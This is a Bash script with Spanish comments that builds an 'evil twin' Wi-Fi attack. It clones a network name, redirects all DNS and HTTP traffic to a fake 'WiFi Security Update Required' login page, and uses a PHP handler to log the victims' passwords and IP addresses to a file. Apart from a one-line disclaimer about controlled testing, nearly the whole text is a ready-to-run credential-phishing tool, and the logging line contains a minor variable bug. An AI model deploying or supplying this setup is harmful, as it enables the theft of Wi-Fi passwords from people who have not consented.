#!/bin/bash

# evil_twin.sh - Crear AP falso para capturar credenciales
# SOLO para pruebas en entornos controlados

if [ "$EUID" -ne 0 ]; then 
    echo "Ejecutar como root"
    exit 1
fi

echo "[*] Introduce el nombre de la red a clonar (SSID):"
read FAKE_SSID
echo "[*] Introduce la interfaz de red con internet (ej: eth0):"
read INTERNET_IFACE

INTERFACE="wlan0"
FAKE_BSSID="00:11:22:33:44:55"

# Instalar dependencias
apt-get install -y hostapd dnsmasq apache2 php

# Configurar Hostapd (AP falso)
cat > /tmp/hostapd.conf << EOF
interface=$INTERFACE
driver=nl80211
ssid=$FAKE_SSID
hw_mode=g
channel=6
wpa=2
wpa_passphrase=FakePassword123
wpa_key_mgmt=WPA-PSK
wpa_pairwise=CCMP
rsn_pairwise=CCMP
EOF

# Configurar Dnsmasq (DHCP + DNS)
cat > /tmp/dnsmasq.conf << EOF
interface=$INTERFACE
dhcp-range=10.0.0.10,10.0.0.250,12h
dhcp-option=3,10.0.0.1
dhcp-option=6,10.0.0.1
server=8.8.8.8
address=/#/10.0.0.1
EOF

# Configurar interfaz
ifconfig $INTERFACE 10.0.0.1 netmask 255.255.255.0

# Habilitar IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -o $INTERNET_IFACE -j MASQUERADE
iptables -A FORWARD -i $INTERNET_IFACE -o $INTERFACE -m state --state RELATED,ESTABLISHED -j ACCEPT
iptables -A FORWARD -i $INTERFACE -o $INTERNET_IFACE -j ACCEPT

# Redirigir HTTP a captive portal
iptables -t nat -A PREROUTING -p tcp --dport 80 -j DNAT --to-destination 10.0.0.1:80

# Crear página de captive portal
mkdir -p /var/www/html/fake
cat > /var/www/html/fake/index.php << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <title>WiFi Login</title>
    <style>
        body { font-family: Arial; background: #f0f0f0; }
        .container { max-width: 400px; margin: 100px auto; background: white; padding: 40px; border-radius: 8px; }
        input { width: 100%; padding: 12px; margin: 10px 0; border: 1px solid #ddd; }
        button { width: 100%; padding: 12px; background: #007bff; color: white; border: none; }
    </style>
</head>
<body>
    <div class="container">
        <h2>WiFi Security Update Required</h2>
        <p>Please enter your WiFi password to continue:</p>
        <form method="POST" action="capture.php">
            <input type="password" name="wifi_pass" placeholder="WiFi Password" required>
            <button type="submit">Connect</button>
        </form>
    </div>
</body>
</html>
EOF

cat > /var/www/html/fake/capture.php << 'EOF'
<?php
if(isset($_POST['wifi_pass'])){
    $password = $_POST['wifi_pass'];
    $ip = $_SERVER['REMOTE_ADDR'];
    $time = date('Y-m-d H:i:s');
    $log = "[$time] IP: $IP | Password: $password\n";
    file_put_contents('/tmp/captured_credentials.txt', $log, FILE_APPEND);
    
    // Redirigir a página de "éxito" o a internet real
    header('Location: https://www.google.com');
    exit();
}
?>
EOF

# Configurar Apache para el captive portal
cat > /etc/apache2/sites-available/fake-ap.conf << EOF
<VirtualHost *:80>
    DocumentRoot /var/www/html/fake
    <Directory /var/www/html/fake>
        AllowOverride All
        Require all granted
    </Directory>
</VirtualHost>
EOF

a2ensite fake-ap.conf
systemctl restart apache2

echo "[*] Iniciando servicios..."
hostapd /tmp/hostapd.conf &
dnsmasq -C /tmp/dnsmasq.conf &

echo "[*] Evil Twin activo. Esperando conexiones..."
echo "[*] Las credenciales se guardarán en /tmp/captured_credentials.txt"
echo "[*] Presiona Enter para detener..."
read

# Limpieza
killall hostapd dnsmasq
iptables -F
iptables -t nat -F
airmon-ng stop ${INTERFACE}mon 2>/dev/null